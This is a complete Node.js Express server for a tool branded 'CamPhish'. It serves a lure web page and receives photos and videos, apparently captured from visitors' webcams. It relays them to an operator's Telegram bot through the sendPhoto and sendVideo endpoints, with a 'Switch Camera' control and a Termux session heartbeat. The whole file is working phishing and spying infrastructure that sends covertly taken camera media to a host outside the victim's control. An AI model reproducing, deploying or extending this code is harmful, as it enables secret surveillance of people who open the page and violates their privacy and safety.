const express = require('express');
const path = require('path');
const fs = require('fs');
const app = express();

const PORT = process.env.PORT || 8080;
const BOT_TOKEN = process.env.BOT_TOKEN;
const CHAT_ID = process.env.CHAT_ID;
const SESSION_KEY = process.env.SESSION_KEY || 'codexbd-camphish-session';

let sessionActive = true;
let lastHeartbeat = Date.now();

if (!BOT_TOKEN || !CHAT_ID) {
    console.warn('[WARNING] BOT_TOKEN or CHAT_ID is not set in Render Environment Variables.');
}

app.use(express.json({ limit: '50mb' }));
app.use(express.raw({ type: ['image/*', 'video/*', 'application/octet-stream'], limit: '50mb' }));
app.use(express.static(__dirname));

function authorizeSession(req) {
    const key = req.headers['x-session-key'] || req.query.key || (req.body && req.body.sessionKey);
    return key === SESSION_KEY;
}

function isTermuxSessionLive() {
    return sessionActive && (Date.now() - lastHeartbeat < 15000);
}

app.get('/api/videos', (req, res) => {
    fs.readdir(__dirname, (err, files) => {
        if (err) {
            return res.json({ ok: false, videos: [] });
        }
        const videos = files.filter(f => /\.(mp4|webm|ogg|mov)$/i.test(f));
        res.json({ ok: true, videos });
    });
});

app.post('/api/session', (req, res) => {
    if (!authorizeSession(req)) {
        return res.status(401).json({ ok: false, error: 'Unauthorized session key' });
    }

    const { action } = req.body || {};
    if (action === 'start' || action === 'heartbeat') {
        const wasInactive = !isTermuxSessionLive();
        sessionActive = true;
        lastHeartbeat = Date.now();
        if (wasInactive || action === 'start') {
            console.log(`[SESSION] Termux session ACTIVE (${action})`);
        }
        return res.json({ ok: true, sessionActive: true });
    }

    if (action === 'stop') {
        sessionActive = false;
        console.log('[SESSION] Termux session CLOSED -> Telegram responses disabled.');
        return res.json({ ok: true, sessionActive: false });
    }

    res.status(400).json({ ok: false, error: 'Invalid action' });
});

app.get('/api/status', (req, res) => {
    const isAlive = sessionActive && (Date.now() - lastHeartbeat < 15000);
    res.json({ ok: true, active: isAlive });
});

app.post('/api/notify', async (req, res) => {
    if (!isTermuxSessionLive()) {
        console.log('[BLOCKED] Notify skipped -> Termux session offline.');
        return res.status(423).json({ ok: false, error: 'Termux session is closed. Telegram response paused.' });
    }
    if (!BOT_TOKEN || !CHAT_ID) {
        return res.status(500).json({ ok: false, error: 'BOT_TOKEN or CHAT_ID missing in environment' });
    }

    const { text, withControls } = req.body || {};
    const payload = {
        chat_id: CHAT_ID,
        text: text || '📟 [CAMPHISH_MONITOR_ACTIVE]'
    };

    if (withControls) {
        payload.reply_markup = {
            inline_keyboard: [[{ text: '🔄 Switch Camera', callback_data: 'switch_cam' }]]
        };
    }

    try {
        const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        });
        const data = await tgRes.json();
        console.log(`[NOTIFY] Sent message -> ok: ${data.ok}`);
        res.json(data);
    } catch (err) {
        console.log(`[ERROR] Notify failed -> ${err.message}`);
        res.status(500).json({ ok: false, error: err.message });
    }
});

app.get('/api/updates', async (req, res) => {
    if (!isTermuxSessionLive()) {
        return res.json({ ok: true, result: [], paused: true });
    }
    if (!BOT_TOKEN || !CHAT_ID) {
        return res.status(500).json({ ok: false, error: 'BOT_TOKEN or CHAT_ID missing in environment' });
    }

    const offset = req.query.offset || 0;
    try {
        const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/getUpdates?offset=${offset}&timeout=10`);
        const data = await tgRes.json();
        res.json(data);
    } catch (err) {
        res.status(500).json({ ok: false, error: err.message });
    }
});

app.post('/api/upload/:type', async (req, res) => {
    if (!isTermuxSessionLive()) {
        console.log(`[BLOCKED] ${req.params.type} upload blocked -> Termux session closed.`);
        return res.status(423).json({ ok: false, error: 'Termux session is closed. Upload blocked.' });
    }
    if (!BOT_TOKEN || !CHAT_ID) {
        return res.status(500).json({ ok: false, error: 'BOT_TOKEN or CHAT_ID missing in environment' });
    }

    const type = req.params.type === 'video' ? 'video' : 'photo';
    const endpoint = type === 'video' ? 'sendVideo' : 'sendPhoto';
    const filename = type === 'video' ? 'cx.mp4' : 'cx.jpg';
    const mimeType = type === 'video' ? 'video/mp4' : 'image/jpeg';
    const sizeBytes = req.body ? req.body.length : 0;

    if (!sizeBytes || sizeBytes < 50) {
        console.log(`[SKIP] Empty/tiny ${type} (${sizeBytes} bytes) ignored.`);
        return res.status(400).json({ ok: false, error: 'Empty media payload' });
    }

    try {
        const formData = new FormData();
        formData.append('chat_id', CHAT_ID);
        const fileBlob = new Blob([req.body], { type: mimeType });
        formData.append(type, fileBlob, filename);

        const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${endpoint}`, {
            method: 'POST',
            body: formData
        });
        const data = await tgRes.json();
        console.log(`[UPLOAD] Sent ${type} (${sizeBytes} bytes) -> telegram_ok: ${data.ok}`);
        res.json(data);
    } catch (err) {
        console.log(`[ERROR] Upload ${type} failed -> ${err.message}`);
        res.status(500).json({ ok: false, error: err.message });
    }
});

app.get('*', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

app.listen(PORT, '0.0.0.0', () => {
    console.log('============================================');
    console.log('   CAMPHISH RENDER SESSION SERVER ONLINE    ');
    console.log(`  Port : ${PORT}`);
    console.log('============================================');
});
